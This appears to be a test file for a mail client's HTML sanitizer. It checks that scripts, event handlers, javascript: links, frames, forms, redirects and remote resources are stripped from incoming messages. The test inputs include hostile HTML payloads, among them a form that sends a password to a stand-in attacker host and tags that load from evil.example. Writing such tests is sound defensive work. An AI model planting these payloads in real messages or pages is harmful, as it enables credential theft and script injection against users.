import { describe, expect, it } from 'vitest';
import { cleanMailHtml, frameDocument, quotableHtml } from './mail-html';

const PICTURE = 'data:image/png;base64,AA==';

function clean(html: string, showRemote = false) {
  return cleanMailHtml(html, { showRemote, inlineImages: new Map([['logo@mail', PICTURE]]) });
}

describe('a message from a stranger', () => {
  it.each([
    ['a script', '<script>steal()</script>'],
    ['an event handler', `<img src="${PICTURE}" onerror="steal()">`],
    ['a link that runs a script', '<a href="javascript:steal()">Click</a>'],
    ['a frame', '<iframe srcdoc="<script>steal()</script>"></iframe>'],
    ['a form', '<form action="https://evil.example"><input name="password"></form>'],
    ['a plugin', '<object data="https://evil.example/steal"></object>'],
    ['a script inside a drawing', '<svg><script>steal()</script></svg>'],
    ['a new base address', '<base href="https://evil.example/">'],
    ['a redirect', '<meta http-equiv="refresh" content="0;url=https://evil.example/">'],
    ['a style sheet', '<link rel="stylesheet" href="https://evil.example/style.css">'],
  ])('loses %s', (_what, html) => {
    const { styles, body } = clean(`<p>Hello</p>${html}`);
    expect(body).toContain('Hello');
    expect(styles + body).not.toMatch(/steal|evil|password/);
  });

  it('shows remote pictures only after the user allows them', () => {
    const html = '<img src="https://shop.example/banner.png" width="600" height="200">';
    expect(clean(html).hasRemote).toBe(true);
    expect(clean(html).body).not.toContain('shop.example');
    expect(clean(html, true).body).toContain('https://shop.example/banner.png');
  });

  it('never loads tracking pixels', () => {
    const pixel = clean('<p>Hi</p><img src="https://track.example/open" width="1" height="1">', true);
    expect(pixel).toMatchObject({ trackers: 1, hasRemote: false });
    expect(pixel.body).not.toContain('track.example');
  });

  it('is framed by a policy that blocks everything but its own styles and pictures', () => {
    const page = (showRemote: boolean) => frameDocument(clean('<p>Hi</p>'), { dark: false, showRemote });
    expect(page(false)).toContain("default-src 'none'; style-src 'unsafe-inline'; img-src data: blob:\"");
    expect(page(true)).toContain("img-src data: blob: 'self' https:\"");
  });

  it('says where a link goes, whatever its text claims', () => {
    const { body } = clean('<a href="https://evil.example/login">https://bank.example</a>');
    expect(body).toContain('title="https://evil.example/login"');
    expect(body).toContain('rel="noopener noreferrer"');
  });

  it('cannot make its frame grow forever', () => {
    const { styles, body } = clean('<style>div{height:100vh}</style><div style="min-height:50dvh">Hi</div>');
    expect(styles + body).not.toMatch(/\dd?vh/);
  });
});

it('shows pictures that came with the message, also when their name is badly encoded', () => {
  expect(clean('<img src="cid:logo%40mail">').body).toContain(PICTURE);
  expect(clean('<p>Hi</p><img src="cid:100%">').body).toContain('Hi');
});

it('folds the history under a reply, but not a message that is nothing else', () => {
  expect(clean('<p>Yes!</p><div class="gmail_quote">Shall we?</div>').body).toContain('<summary>');
  expect(clean('<div class="gmail_quote">Shall we?</div>').body).not.toContain('<summary>');
});

it('quotes a message without its styles and attached pictures', () => {
  const quoted = quotableHtml('<style>p{color:red}</style><p>Hi</p><img src="cid:logo@mail">');
  expect(quoted).toBe('<p>Hi</p>');
});
